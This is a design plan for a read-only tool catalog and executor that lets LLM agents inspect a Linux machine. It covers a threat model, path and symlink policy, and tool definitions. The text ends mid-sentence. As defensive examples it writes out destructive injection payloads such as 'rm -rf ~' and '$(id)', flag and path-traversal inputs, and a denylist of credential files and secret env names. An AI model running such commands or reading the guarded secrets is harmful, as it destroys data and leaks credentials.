# Read-Only Local System Tool Catalog — Implementation Plan (v2)

**Status:** Reviewed, decisions resolved, ready for implementation
**Date:** 2025-11-25
**Supersedes (fully):** `docs/research/tool.py`
**Review basis:** all open questions in v1 (§11 Q1–Q7) resolved; 36 review findings
folded in. See §14 for traceability.

**Decisions recorded (v2):**

| ID | Decision |
| --- | --- |
| R1 | Scope = the four requested families, minus every tool that cannot be served without following a symlink. **v1 ships 16 tools.** |
| R2 | Enforcement = declarative JSON + reference executor (argv arrays, never `shell=True`). |
| R3 | Path scope = home + cwd + `/etc`, `/usr/share`, `/opt`, `/proc`, `/usr/bin`, `/usr/sbin`, minus the denylist. |
| R4 | Document shape = one versioned JSON document with an embedded `policy`. |
| R5 | **Symlink policy is absolute**: a path is acceptable only if *every* component is a non-symlink. Validators resolve first; handlers may only open the already-validated, symlink-free path. No exemptions, no per-tool escape hatches. Tools that cannot work under this rule are dropped, not exempted. |
| R6 | **The executor performs no writes of any kind**, including logging. Audit records are held in a bounded in-memory ring buffer, exposed to the host via `get_audit()` and an optional host-supplied callback. Rejected calls are audited too. |
| R7 | **Portability claim softened**: `tools.json` stays language-neutral *data*, but validator semantics are Python-defined reference behaviour for v1. No second-language loader, no cross-language conformance suite. |
| R8 | Binary files: refused, with a magic-byte classification returned in the error payload. No `read_bytes`/base64 tool. |
| R9 | Platform: Linux-only v1, with runtime capability detection and `E_UNSUPPORTED_PLATFORM`. |
| R10 | Config formats: `json`, `toml`, `ini`. YAML deferred; the `env` format is removed (it collided with the `**/.env` deny pattern). |
| R11 | `command_available` never executes a binary. |
| R12 | One opaque path error code (`E_PATH_REFUSED`) for outside-sandbox, deny-matched and symlink-refused alike. Details only via the local CLI's `--explain`. |
| R13 | Timeouts are split: `timeout_seconds` (hard, argv only) vs `deadline_seconds` (cooperative, native only, checked between iterations). |
| R14 | Verification gates run from `scripts/check.sh`; no hosted CI config in v1. |
| R15 | `docs/research/tool.py` stays **byte-identical** as historical reference. |

---

## 1. Goal

Produce a **language-neutral tool catalog** (`tools.json`) that describes a set of
read-only tools an agent (or any LLM harness) can use to inspect the local
computer, plus a **reference Python executor** that implements them.

Two hard requirements drive every decision below:

1. **No modification.** No tool may create, write, rename, delete, chmod, or
   otherwise alter any file, directory, process, service, or setting — *and
   neither may the executor itself*. "Read-only" is a structural property, not a
   promise, and it covers the harness as well as the tools.
2. **No injection.** No tool input may reach a shell, and no input may be
   reinterpreted as a command, flag, or second command. Wildcards must be
   expanded by our own code against a validated root — never by a shell.

A third, softer requirement shapes the catalog: it must be **usable outside
Python**. `tools.json` is pure data: no Python, no import paths, no host
identifiers. Any program with a JSON parser can read the catalog, render a model
payload from it, and apply its structural constraints.

**What that does *not* buy (R7).** The *semantics* of the validators
(`sandboxed-path`, `glob-pattern`, `systemd-unit-name`, …) are defined by this
plan and implemented in Python; JSON Schema can name them but cannot execute
them. A consumer written in another language must reimplement them from §7.2 and
§15 and is **not** guarded by our tests. v1 claims structural portability, not
behavioural portability.

---

## 2. Current state and what must change

`docs/research/tool.py` is a prototype of an OpenAI-style function-calling loop
with exactly one tool: `run_shell_command`, whose only guard is a
`parameters.command.enum` of `['df -h', 'free -m', 'uptime']`.

Three defects make it unsuitable as a base:

| # | Defect | Consequence |
| --- | --- | --- |
| D1 | `execute_local_tool` **never validates** `arguments['command']` against the enum. | `{"command": "df -h; rm -rf ~"}` executes. The enum is advisory to the model only. |
| D2 | `subprocess.run(cmd, shell=True, ...)` | Every shell metacharacter (`;` `&&` `\|` `$( )` backtick newline redirect) is live. |
| D3 | Free-form string parameter named `command` | The schema itself invites arbitrary strings. No amount of enum discipline fixes a string-typed command slot. |

The new design removes all three: **no `shell=True` anywhere, no free-form
command parameter anywhere, and every input re-validated by the executor
regardless of what the schema says.** The schema constrains the model; the
executor constrains reality. Neither alone is sufficient.

`tool.py` stays byte-identical as historical reference (R15). Its shebang is
malformed (`#! usr/bin/env python3`, missing the leading `/`), so it is a
prototype of *shape*, not a runnable script; the plan does not fix it and does
not cite it as an executable example. A new `examples/load_and_call.py`
demonstrates the replacement loop.

---

## 3. Design principles

**P1 — Native first.** If a stdlib call or a file read answers the question, use
it instead of spawning a binary. `list_directory` uses `os.scandir`, not `ls`;
`disk_usage` uses `os.statvfs`, not `df`; `memory_usage` parses `/proc/meminfo`,
not `free`. Fewer binaries means fewer flag surfaces, fewer shells a binary
might itself invoke, and no locale/version output drift.

**P2 — Only three parameter kinds.** Every tool parameter is a `path`, a
`pattern`, a `bounded scalar` (`integer` with min/max, `boolean`, or a closed
`enum`), or a `query string` that is only ever consumed by *our* code
(regex/FNMAtch applied in-process). There is no `command`, `args`, `flags`,
`extra_args`, or `options` parameter, ever, in any tool.

**P3 — argv arrays are static; only validated slots vary.** For the few tools
that must shell out, the binary and every fixed flag are literals in
`tools.json`. User input fills *named slots*, one per array element, each with a
declared validator. Substitution is per-element — never string concatenation
into a command line.

**P4 — `--` before every variable slot.** Any slot that lands in argv is
preceded by a `--` terminator in the template, so a value like `-rf` or
`--output=/etc/foo` can never be parsed as a flag.

**P5 — Validate, don't trust the schema.** The executor re-runs every structural
check the JSON Schema declares, and adds checks the schema cannot express
(path policy, symlink policy, file-type checks, deny patterns, work budgets). A
malicious or buggy model that fabricates arguments gets rejected before any
syscall.

**P6 — Fail closed.** Unknown tool, unknown parameter key, unsupported enum
value, unreadable path, missing binary, exhausted budget → structured error
envelope. No tool ever falls back to a broader behavior on unexpected input.

**P7 — Bounded by construction.** Every tool has explicit byte, line, entry,
visit, depth, and time caps. Crucially the caps bound **work performed**, not
just results returned: a walker stops after `max_visited` nodes even if it has
found nothing to return. A read-only tool that can exhaust memory or hang is a
denial of service, not a read-only tool.

**P8 — No symlinks, anywhere (R5).** A path is acceptable only if every
component `lstat`s as a non-symlink. This is stricter than the usual
"resolve-then-contain" rule on purpose: it removes the resolve/open race
entirely, at the cost of four tools (§6.1).

**P9 — The harness writes nothing (R6).** No log files, no caches, no temp
files, no pid files. Observability is delivered to the caller in memory.

---

## 4. Threat model

| ID | Attack | Mitigation | Verified by |
| --- | --- | --- | --- |
| T1 | Shell metacharacters in a parameter (`; rm -rf /`, `` `id` ``, `$(id)`, `\n`, `\|`, `>`) | `shell=False` everywhere; no shell binary is ever in a template; metacharacters in a path are inert data | Injection corpus via monkeypatched `subprocess.Popen` that fails on `shell=True` |
| T2 | Flag injection (`-rf`, `--output=/etc/x`, `-o`, `--exec`) | Fixed argv templates; `--` terminator before every slot; leading `-` rejected by every token validator; no user-supplied flags by construction | Slot validator tests; negative-name corpus |
| T3 | Wildcard/glob injection (`*`, `?`, `[a-z]`, `**`) reaching a shell or a binary that expands it | Globs are **never** passed to a binary. `find_paths`/`search_text` receive a literal pattern, validate its charset, and expand it in-process against a validated root | Glob corpus asserting expansion came from our walker |
| T4 | Path traversal (`../../etc/shadow`) | Reject `..` segments **before** resolution; `expanduser` → `abspath` → `lstat` walk of every component → each must be a non-symlink → the *validated* path string is what handlers open | Traversal corpus |
| T5 | Symlink escape (in-root link → out-of-root target) | Structural: any symlink component is refused, so there is nothing to escape *through*. No `realpath`-then-open window exists because `realpath` is never the thing that gets opened | Symlink fixture tests (escaping, in-root, dangling, directory-link, hardlink-adjacent) |
| T6 | Special files hang or explode (`/dev/zero`, FIFO, `/proc/kcore`, `/proc/self/mem`) | `/dev` denied; `/proc/**/mem`, `/proc/**/environ`, `/proc/**/fd/**`, `/proc/**/map_files/**` denied; only `S_ISREG` accepted for content reads; `O_NONBLOCK`; `fstat` on the **open fd** (not the path) to defeat TOCTOU; byte cap enforced during read | Device/FIFO fixture tests |
| T7 | A "read-only" binary that writes (`find -delete`, `tar`, `git` hooks, `systemctl` verbs other than `show`) | Binary allowlist is minimal (`systemctl show`, `dpkg-query -W`, `rpm -qa`, `pacman -Q`); each template contains only read verbs; `git`, `find`, `tar`, `mount`, `journalctl` and friends are excluded from v1 | Poisoned-catalog linter tests |
| T8 | Secret leakage (`~/.ssh/id_*`, `~/.gnupg`, `/etc/shadow`, `AWS_*`) | `denied_paths` applied to both the requested and the abs-resolved-string path; env names filtered through `denied_env_patterns`. **Honest limit:** path-based denial cannot see a hardlink to a denied inode (§16) | Denylist tests |
| T9 | Output flooding / memory exhaustion | argv tools are read **incrementally** with a hard byte cap and the child killed on exceed (never `capture_output`); native tools cap bytes, lines, entries, visits, depth, matches and deadline | Oversized-fixture tests asserting bytes actually read and child termination, not just `truncated` |
| T10 | Environment inheritance smuggling (`PATH` hijack, `LD_PRELOAD`, `GIT_PAGER`, `PAGER`) | Child env is built explicitly per template (`PATH=/usr/bin:/usr/sbin`, `LC_ALL=C`, nothing else); parent env is never forwarded; `PATH` deliberately excludes `/bin` and `/sbin` because they are symlinks on merged-`/usr` systems | Env assertion test |
| T11 | Race between validate and open | The validator hands the handler an absolute, symlink-free path string (T5); handlers open exactly that string with `O_NOFOLLOW\|O_CLOEXEC` and `fstat` the fd | Code review + fixture test |
| T12 | Tool called as root / with elevated privileges | Executor refuses to run when `os.geteuid() == 0`; `sudo` is on no allowlist | Unit test with euid patched |
| T13 | Denylist bypass via hardlink (`~/backup` → `~/.ssh/id_rsa`) | Not mitigated by path checks. Documented as a residual risk; kernel enforcement (Landlock, §17) is the fix | Documented limitation + Landlock step |
| T14 | The audit trail being a write vector | Executor writes nothing; audit lives in a bounded in-memory deque (R6) | `test_no_write.py` asserts zero write syscalls across the whole suite |
| T15 | Name-service lookups as covert network/hang (`pwd`, `grp` via NSS/LDAP) | `list_processes.resolve_names` defaults to `false`; no tool calls `pwd`/`grp` unless explicitly requested | Test asserts no NSS call on the default path |

**Non-mitigations, stated honestly.** Purely userspace validation cannot stop a
kernel or a helper binary from misbehaving, and cannot stop an attacker who
already controls this process. §17 adds *kernel-enforced* read-only via Landlock
(verified active on this machine: `landlock` is in `/sys/kernel/security/lsm`).
That is hardening, not a prerequisite.

---

## 5. The `tools.json` document

Single versioned document. Loaders extract `.tools` to build the model payload;
validators check the whole file plus the linter rules of §5.7.

### 5.1 Top-level structure

```json
{
  "schema_version": "1.0.0",
  "catalog": {
    "name": "read_tools",
    "description": "Read-only inspection tools for a local Linux system.",
    "handler_registry": "read_tools",
    "platforms": ["linux"],
    "notes": "No tool in this catalog modifies state. See policy."
  },
  "policy": { "...": "see 5.3" },
  "limits_defaults": { "...": "see 5.4" },
  "tools": [ "...": "see 5.2" ]
}
```

`tools[].exec.handler` is a **logical identifier** (e.g. `filesystem.read_file`),
not an import path. Each host program resolves it through its own registry. That
is what keeps the file free of language bindings.

`schema_version` follows SemVer with these loader rules: same major → load and
warn on minor mismatch; different major → `E_INVALID_CATALOG`, refuse to load.
Unknown keys anywhere → `E_INVALID_CATALOG`.

### 5.2 Tool object

```json
{
  "name": "read_file",
  "title": "Read text file",
  "category": "filesystem",
  "read_only": true,
  "description": "Returns at most `limit` lines of a UTF-8 text file starting at line `offset`. Refuses binary files (classified magic bytes are returned in the error) and any path containing a symlink component. Every component of the path must be a non-symlink inside policy.allowed_roots.",
  "exec": { "kind": "native", "handler": "filesystem.read_file" },
  "parameters": {
    "type": "object",
    "additionalProperties": false,
    "required": ["path"],
    "properties": {
      "path":   { "type": "string", "minLength": 1, "maxLength": 4096,
                  "x-validator": "sandboxed-path",
                  "description": "Absolute or ~-relative path to a regular text file." },
      "offset": { "type": "integer", "minimum": 1, "default": 1,
                  "description": "1-based first line to return." },
      "limit":  { "type": "integer", "minimum": 1, "maximum": 2000, "default": 200,
                  "description": "Maximum number of lines." }
    }
  },
  "returns": {
    "type": "object",
    "required": ["path", "lines", "total_lines", "truncated", "content"],
    "properties": {
      "path": {"type": "string"}, "lines": {"type": "integer"},
      "total_lines": {"type": "integer"}, "truncated": {"type": "boolean"},
      "content": {"type": "string"}
    }
  },
  "limits": { "max_output_bytes": 262144, "max_input_bytes": 1048576, "max_lines": 2000 }
}
```

Two deliberate deviations from v1:

- **`x-validator` instead of `format`** (R7, finding M5). JSON Schema `format` is
  annotation-only by default and unknown custom formats are *silently ignored*,
  so a `format`-based design guarantees nothing. `x-validator` is an explicit
  annotation whose *name* is schema-checked against a closed enum; the executor
  refuses to dispatch a parameter carrying an `x-validator` it does not
  implement, and the catalog loader refuses the file.
- **Limits come from the closed set of §5.4 keys only** (finding B2).

`returns` is a contract, not decoration: the executor validates handler output
against it when `READ_TOOLS_STRICT_RETURNS=1` (set by the test suite and by
`scripts/check.sh`). Production dispatch does not pay for it.

### 5.3 `policy` block

```json
{
  "allowed_roots": ["~", "{cwd}", "/etc", "/usr/share", "/opt", "/proc",
                    "/usr/bin", "/usr/sbin"],
  "denied_paths": [
    "**/.ssh/**", "**/.gnupg/**", "**/.aws/**", "**/.config/gh/**",
    "**/.mozilla/**", "**/.config/google-chrome/**", "**/.config/chromium/**",
    "**/.kube/config", "**/.docker/config.json", "**/.netrc",
    "**/.git-credentials", "**/.npmrc", "**/.pypirc", "**/.env",
    "/etc/shadow*", "/etc/gshadow*", "/etc/sudoers*", "/etc/sudoers.d/**",
    "/etc/ssl/private/**", "**/*.pem", "**/*.key", "**/*.p12", "**/*.pfx",
    "**/id_rsa*", "**/id_ed25519*", "**/id_ecdsa*",
    "/proc/**/environ", "/proc/**/mem", "/proc/**/fd/**",
    "/proc/**/map_files/**", "/proc/kcore", "/proc/sysrq-trigger",
    "/dev/**"
  ],
  "denied_env_patterns": ["*KEY*", "*TOKEN*", "*SECRET*", "*PASSW*", "*CRED*",
                          "*SESSION*", "*AUTH*", "*PROXY*"],
  "symlink_policy": "deny-any-component",
  "require_regular_file_for_read": true,
  "deny_when_running_as_root": true,
  "child_env": { "PATH": "/usr/bin:/usr/sbin", "LC_ALL": "C" },
  "binary_allowlist": ["systemctl", "dpkg-query", "rpm", "pacman"],
  "output_sanitize": { "strip_control_chars": true }
}
```

Notes that matter for implementation:

- `{cwd}` is resolved by the loader at startup; the file itself stays
  machine-independent. `~` likewise.
- **`/sys` is not an allowed root.** Every tool that needed it was dropped (§6.1).
- **`/bin`, `/sbin`, `/lib` are *not* allowed roots and must never appear in a
  `PATH` here** — on merged-`/usr` systems (including the target machine) they
  are symlinks, and a `PATH` containing them lets `command_available` return
  `/bin/tool`, which policy then refuses. Hence `/usr/bin:/usr/sbin`.
- `denied_paths` glob semantics are a documented subset (ECMA-262-ish), specified
  before implementation in `docs/research/denied-path-glob-semantics.md`
  (Step 1) and summarized in §15. Summary: `*` = any run of characters except
  `/`; `**` = zero or more whole path segments; `?` = one character except `/`;
  no brace expansion, no case folding, no backslash escapes.
- Deny matching is applied to **two strings**: the requested absolute path as
  written (after `abspath`, before any resolution) and the same path with `.`
  and redundant `/` normalized. It is never applied to a `realpath` we then
  open, because we never open one.
- `denied_env_patterns` is deliberately coarse (finding M1/M25). Env filtering by
  name pattern is best-effort: it cannot catch a secret in a variable with an
  innocuous name. `read_env_var` therefore also refuses names ending in `_FILE`
  and any value that is itself a readable path under a denied pattern.
- Removed in v2: `output_sanitize.max_invalid_utf8_ratio` (declared, never
  referenced by the pipeline — finding M24). Binary detection is magic-byte
  based, not ratio based.

### 5.4 `limits_defaults`

```json
{ "max_output_bytes": 262144, "max_input_bytes": 1048576, "max_lines": 2000,
  "max_entries": 1000, "max_visited": 50000, "max_depth": 8,
  "max_matches": 500, "deadline_seconds": 5, "timeout_seconds": 15 }
```

**Meaning of each key (this is a contract, not a suggestion):**

| Key | Applies to | Bounds |
| --- | --- | --- |
| `max_output_bytes` | both | Bytes of the *result payload* after encoding, and bytes read from a child's stdout (enforced incrementally, not after the fact) |
| `max_input_bytes` | both | Bytes read from any single input file, and total bytes scanned by a walker |
| `max_lines` | native | Lines materialised into a result |
| `max_entries` | native | Items returned to the caller |
| `max_visited` | native | Nodes/directories/files *examined*, regardless of matches (finding M10) |
| `max_depth` | native | Directory recursion depth from the root |
| `max_matches` | native | Pattern/regex hits reported |
| `deadline_seconds` | **native only** | Cooperative budget, checked between iterations; exceeded → `E_DEADLINE_EXCEEDED` with partial results dropped |
| `timeout_seconds` | **argv only** | Hard wall clock for the child; exceeded → `E_TIMEOUT` after `SIGTERM`, then `SIGKILL` after 250 ms |

Per-tool `limits` may only **lower** these. A tool declaring a higher value, a
key outside this set, `timeout_seconds` on a native tool, or `deadline_seconds`
on an argv tool is rejected (schema where expressible, linter otherwise — §5.7).
This makes the file safe to accept from an untrusted source.

### 5.5 `argv` exec form

```json
{
  "name": "service_status",
  "category": "system_state",
  "read_only": true,
  "description": "Reports LoadState/ActiveState/SubState/UnitFileState for a systemd unit. Never starts, stops, enables, or reloads anything.",
  "exec": {
    "kind": "argv",
    "binary": "systemctl",
    "argv": ["show", "--no-pager", "--no-legend",
             "--property=LoadState,ActiveState,SubState,UnitFileState,FragmentPath",
             "--", "{unit}"],
    "slots": {
      "unit": { "from": "unit", "validator": "systemd-unit-name" }
    },
    "env": { "PATH": "/usr/bin:/usr/sbin", "LC_ALL": "C", "SYSTEMD_PAGER": "cat" },
    "cwd": "/", "stdin": "devnull"
  },
  "parameters": {
    "type": "object", "additionalProperties": false, "required": ["unit"],
    "properties": {
      "unit": { "type": "string", "maxLength": 128,
                "x-validator": "systemd-unit-name",
                "description": "Unit name, e.g. ssh.service. Must not start with '-'." }
    }
  },
  "limits": { "max_output_bytes": 8192, "timeout_seconds": 3 }
}
```

Verified on the target machine: `systemctl show --no-pager --no-legend
--property=… -- dbus.service` exits 0 and prints `Key=Value` lines. Output
parsing is line-based `key=value` → dict; unknown keys are dropped, not passed
through.

Slots are **named and validated individually**; `--` is in the template; `stdin`
is `devnull` so nothing can consume a pipe; `cwd` is `/` so relative paths cannot
depend on the host's directory.

### 5.6 `toolfile.schema.json` — what the schema *can* enforce

A separate JSON Schema (draft 2020-12) validating the document's structure.

| Constraint | Expressible in JSON Schema? | Mechanism |
| --- | --- | --- |
| No unknown keys at any level | ✅ | `additionalProperties: false` |
| `exec.kind` ∈ `{native, argv}` | ✅ | `enum` |
| `shell` key cannot appear anywhere | ✅ | `additionalProperties: false` at every level |
| `exec.argv[]` items are strings | ✅ | `items: {"type": "string"}` |
| Forbidden parameter names (`command`, `cmd`, `args`, `arguments`, `flags`, `options`, `extra*`) | ✅ | `propertyNames: {"not": {"pattern": "^(command\|cmd\|args\|arguments\|flags\|options\|extra.*)$"}}` |
| `read_only` is `true` for every tool | ✅ | `"const": true` |
| `x-validator` is a known name | ✅ | `"enum": [...declared validator names...]` |
| `limits` keys ∈ closed set; `timeout_seconds` forbidden on native; `deadline_seconds` forbidden on argv | ✅ | `additionalProperties: false` + `if/then` on `exec.kind` |
| `limits.* ≤ limits_defaults.*` | ❌ | linter |
| `exec.binary` ∈ `policy.binary_allowlist` | ❌ | linter |
| Every argv slot placeholder is preceded by `--` | ❌ | linter |
| Every `exec.slots[x].validator` has a matching `parameters[x].x-validator`, and `from` names a required parameter | ❌ | linter |
| `allowed_roots` entries are absolute, symlink-free after expansion, and none is `/` | ❌ | linter |

**(Correction to v1**: v1 §5.6 implied all six of its bullets were published-schema
constraints and claimed "any consuming program can verify a catalog before
loading it". Four of them are not expressible in JSON Schema at all — there is no
cross-object numeric comparison, no array-index ordering rule, and no
schema-reference into a sibling `policy` object. Findings B3/M5.)**

### 5.7 `tools/lint_catalog.py` — what the schema cannot enforce

A ~150-line checked-in Python linter, invoked by `scripts/check.sh`, `catalog.py`
at load time, and `tests/test_lint_catalog.py`. Emits one JSON object per
violation `{code, path, message}`. Error codes: `L_LIMIT_EXCEEDS_DEFAULT`,
`L_LIMIT_KEY_UNKNOWN`, `L_BINARY_NOT_ALLOWLISTED`, `L_SLOT_WITHOUT_TERMINATOR`,
`L_SLOT_VALIDATOR_MISMATCH`, `L_FORBIDDEN_PARAM_NAME` (belt-and-braces with the
schema), `L_ROOT_UNSAFE`, `L_TOOL_COUNT_MISMATCH`, `L_READ_ONLY_FALSE`,
`L_DUPLICATE_TOOL_NAME`.

Because the linter ships in the repo, a non-Python consumer can still verify a
catalog — by reading its rules, not by reusing it. That is the honest version of
v1's claim.

---

## 6. Tool catalog — 16 tools

`N` = native (no subprocess), `A` = argv allowlist. All limits shown are
per-tool overrides of §5.4.

### 6.1 What is *not* in the catalog, and why

Four v1 tools were dropped rather than exempted (R1, R5). Each one's data source
is a symlink on the target machine, verified:

| Dropped tool | Broken by | Verified | Replacement available to callers |
| --- | --- | --- | --- |
| `read_os_release` | `/etc/os-release → ../usr/lib/os-release` | `lrwxrwxrwx` | `read_file` on `/usr/lib/os-release`, or `read_structured_config` with `format: "env"`… not available — use `read_file` plus the caller's own `KEY=value` split, or `find_paths`/`search_text` |
| `list_mounts` | `/proc/mounts → self/mounts` | `lrwxrwxrwx` | none in v1 |
| `network_interfaces` | `/sys/class/net/<if> → ../../devices/…` | `lrwxrwxrwx` | none in v1 |
| `listening_ports` | `/proc/net → self/net` | `lrwxrwxrwx` | none in v1 |

Two of these could be re-sourced without following symlinks
(`/proc/<own-pid>/mountinfo`, `/proc/<own-pid>/net/*`); that was considered and
**rejected** in favour of the absolute rule (R5), because it would place
`os.getpid()` into a path the validator must special-case. §17 records what would
restore them.

Note the residual hole this leaves: an agent cannot see mount points, network
interfaces, or listening sockets in v1. That is a deliberate capability-for-
guarantee trade, and callers should be told so in `README.md`.

### Family 1 — File & directory reads

| Tool | Kind | Parameters | Bounds / notes |
| --- | --- | --- | --- |
| `read_file` | N | `path`, `offset`≥1, `limit`≤2000 | Algorithm: validate path → open `O_RDONLY\|O_NOFOLLOW\|O_CLOEXEC\|O_NONBLOCK` → `fstat` the fd → require `S_ISREG` → read up to `min(max_input_bytes, 8 KiB)` and classify magic bytes (ELF/PNG/JPEG/gzip/zip/PDF/sqlite/GZ/BZ2/XZ/7z/MP4/Ogg/WASM/PE), refuse with `E_BINARY_FILE` + `detected` if binary or if a NUL appears in that window → continue reading, tracking line numbers, until `offset` reached and `limit` lines or `max_output_bytes` collected → report `lines`, `total_lines` (counted to EOF within `max_input_bytes`; `null` if the input cap was hit) and `truncated`. `E_TOO_LARGE` is **never** decided from `st_size` (procfs/sysfs report 0 — finding M7). |
| `list_directory` | N | `path`, `depth`≤8, `include_hidden`, `limit`≤1000, `sort` enum(`name`,`mtime`,`size`), `order` enum(`asc`,`desc`) | `os.scandir`, breadth-first, entries sorted deterministically before the `limit` is applied so results are reproducible (finding M10). Each entry: name, `type` (from `lstat`: `file`/`dir`/`symlink`/`fifo`/`socket`/`device`), size, mtime, mode. **Symlink entries are reported but never descended**; denied entries are **omitted entirely** (finding M2) and counted in `meta.skipped`. `limit` caps total entries emitted; traversal stops when it is reached (partial-branch output is not returned). |
| `stat_path` | N | `path` | `lstat`-based; `follow_symlinks` **removed** (it contradicted R5). Returns mode, uid/gid (+ names only when `resolve_names: true`, default **false** — finding M15), size, mtime/ctime/atime, `is_*` flags. A path whose final component is a symlink is refused with `E_PATH_REFUSED` (uniform rule); use `list_directory` on the parent to see symlink entries. |
| `read_structured_config` | N | `path`, `format` enum(`json`,`toml`,`ini`), `key` (dotted path, optional) | Parses in-process (`json`, `tomllib`, `configparser` with interpolation disabled). Returns the subtree at `key` or the whole document within caps. Malformed input → `E_PARSE_FAILED` (not `E_UPSTREAM_FAILED` — finding M3). `yaml` and `env` are deliberately absent (R10). |
| `hash_file` | N | `path`, `algorithm` enum(`sha256`,`sha1`,`md5`) | Streams in 64 KiB chunks with a `deadline_seconds` check between chunks; returns hex digest + bytes hashed + `complete` (false if the deadline or `max_input_bytes` stopped it early). `E_TOO_LARGE` is never fatal here: partial hashes are reported with `complete: false` (finding M7). |

### Family 2 — Search & discovery

| Tool | Kind | Parameters | Bounds / notes |
| --- | --- | --- | --- |
| `find_paths` | N | `root`, `name_pattern` (glob), `path_pattern` (glob, optional), `kind` enum(`file`,`dir`,`symlink`,`any`), `max_depth`≤8, `include_hidden`, `limit`≤1000 | Own recursive walk + matcher. `name_pattern` matches the entry's basename; `path_pattern` matches the `/`-joined path **relative to `root`** (finding M10). Patterns validated: ≤256 chars, no NUL/newline, no `..` segment, no leading `-`. **Never** passed to `find`/`fd`. Budgets: `max_visited` 50000 (nodes examined), `max_entries` 1000, `deadline_seconds` 5. Symlinked directories are never descended; denied paths are pruned and counted in `meta.skipped`. |
| `search_text` | N | `root`, `files_pattern` (glob), `query`, `regex` bool, `case_sensitive` bool, `context_lines`≤5, `max_matches`≤500 | Enumerate matching regular files under `root` (same walker and pruning as `find_paths`), then per file: `max_input_bytes` cap, regex (`re`, length-capped pattern, `re.escape` for literal mode) or `str.find`, cap on matches. Budgets: `max_visited` 50000, `max_input_bytes` 1 MiB **per file and 64 MiB in total** (finding M10). Catastrophic-backtracking guard: pattern length ≤256 and a per-file `deadline_seconds` check between chunks; on deadline, return partial results with `truncated: true`. |
| `command_available` | N | `name` (`^[A-Za-z0-9._+-]{1,64}$`, no `/`, no leading `-`) | Searches `policy.child_env.PATH` directories **in order**, `lstat`s each candidate, and returns the first hit whose full component chain is symlink-free — so it never reports `/bin/bash` (finding: `/bin` is a symlink here). Returns path, mode bits, size, and, when the file is an ELF, the `EI_CLASS`/machine and `PT_INTERP` string read from the header. **Does not execute** the binary (R11). |

### Family 3 — Config & state inspection

| Tool | Kind | Parameters | Bounds / notes |
| --- | --- | --- | --- |
| `list_env_names` | N | `prefix` (optional, `^[A-Za-z_][A-Za-z0-9_]*$`) | Names only, sorted, filtered by `denied_env_patterns`. Never values. |
| `read_env_var` | N | `name` (`^[A-Za-z_][A-Za-z0-9_]{0,127}$`) | Single exact name; refused if it matches `denied_env_patterns`, ends in `_FILE`, or its value is an existing path matching a deny pattern. Values truncated at 4096 bytes. |
| `service_status` | A | `unit` (`systemd-unit-name`) | `systemctl show` with a fixed read-only property list. No write verb appears in the template. Missing binary → `E_BINARY_MISSING`; non-zero exit → `E_UPSTREAM_FAILED` with the child's stderr tail (≤512 bytes, control chars stripped). |
| `list_installed_packages` | A | `manager` enum(`auto`,`dpkg`,`rpm`,`pacman`), `limit`≤2000 | `auto` resolves via `/etc/os-release`'s `ID`/`ID_LIKE` (Ubuntu/Debian→dpkg, Fedora/RHEL…→rpm, Arch→pacman), falling back to "first allowlisted binary that `command_available` can see", and **never** by executing a probe (R11). Fixed read verb per manager: `dpkg-query -W -f=${Package}\t${Version}\n`, `rpm -qa`, `pacman -Q`. Output is streamed through the bounded reader (T9/B5). Any `name_filter` is applied to our captured output, never to the binary. Missing binary → `E_BINARY_MISSING`. |

### Family 4 — System & process metrics

| Tool | Kind | Parameters | Bounds / notes |
| --- | --- | --- | --- |
| `disk_usage` | N | `path` (required, default `{cwd}`) | `os.statvfs` → total/used/free bytes + inodes; human-readable strings computed by us (output-stage formatting, §8). **`/` is not a valid default** — `/` is under no allowed root, so the v1 default was unreachable (finding M30). `{cwd}` is on the same filesystem as `/` in the common case, which is what the `tool.py` prompt actually asks for. Residual risk: `statvfs` on a hung mount blocks; `deadline_seconds` cannot interrupt it (§7.4). |
| `memory_usage` | N | — | Parses `/proc/meminfo` (`MemTotal`, `MemAvailable`, `MemFree`, `SwapTotal`, `SwapFree`, `Cached`, `Buffers`) → bytes + percentages. No `free`. |
| `load_average` | N | — | `os.getloadavg()`, uptime and btime from `/proc/uptime` + `/proc/stat`. No `uptime`. |
| `list_processes` | N | `sort` enum(`cpu`,`mem`,`pid`), `order` enum(`asc`,`desc`), `limit`≤200, `fields` (closed subset), `resolve_names` bool (default `false`) | Scans `/proc/<pid>/`, skipping non-directory and symlink entries (`self`, `thread-self`, `net`, `mounts`, …) and vanishing pids (`E_NOENT` → counted in `meta.skipped`, never fatal — finding M23). `/proc/<pid>/stat` is parsed by taking the **last** `)` as the end of field 2 so a `comm` containing spaces or parentheses cannot shift fields (finding M9). User/group names are resolved only when `resolve_names: true`, and then via `pwd`/`grp` with the NSS caveat documented (T15). No `ps`. |

**Dropped-tool summary for §12/§13:** 20 v1 tools − 4 symlink-blocked = **16**.

---

## 7. Executor contract

### 7.1 Dispatch pipeline (every call, in order)

Every step returns through the single `_finish()` exit, which appends an
**in-memory** audit record (R6) for success *and* for every rejection — the
security-relevant events are exactly the rejected ones (finding B4).

1. **Refuse privileged execution** — if `geteuid() == 0` and
   `policy.deny_when_running_as_root` → `E_PRIVILEGED`.
2. **Tool lookup** — exact match on `name` (no prefix, no case-folding, no fuzzy
   match) → else `E_UNKNOWN_TOOL`.
3. **Structural validation** — reject unknown keys, missing required keys, wrong
   types, out-of-range integers, values outside enums, strings failing
   `pattern`/`maxLength`, and any `x-validator` name this executor does not
   implement → `E_INVALID_ARGUMENT` with the offending key.
4. **Default resolution** — JSON Schema `default` is annotation-only, so the
   executor applies defaults **here**, after structural validation and before
   semantic validation (finding M6). Defaults may not introduce values that fail
   their own constraints; the loader asserts this at startup.
5. **Semantic validation** — the per-parameter validator chain of §7.2, which is
   where path policy, deny matching, symlink policy and token shape live.
6. **Limits** — merge tool `limits` over `limits_defaults`, taking
   `min(tool, default)` per key; timeouts are already kind-checked by the schema.
7. **Execute** — native handler (given a validated, symlink-free absolute path
   plus a `Deadline`) or argv builder (`shell=False`, `stdin=DEVNULL`, explicit
   `env`, `cwd='/'`, `start_new_session=True`, `close_fds=True`, `Popen` +
   incremental bounded read — **never** `capture_output`).
8. **Post-process** — decode with `errors='replace'`, strip control characters,
   enforce `max_output_bytes`, set `truncated`, and (in strict mode) validate
   against `returns`.
9. **Audit** — append to the bounded ring buffer (default 1024 records): call id,
   monotonic timestamp, tool, validation outcome, **which validator rejected and
   why (details live here, not in the envelope)**, effective limits, duration,
   exit code, bytes out, `skipped`/`errors` counters, and argument *names* plus
   path strings. **No environment values, no file contents, no query strings.**
10. **Return envelope.**

No step may be skipped. The executor never re-reads `tools.json` mid-call, so a
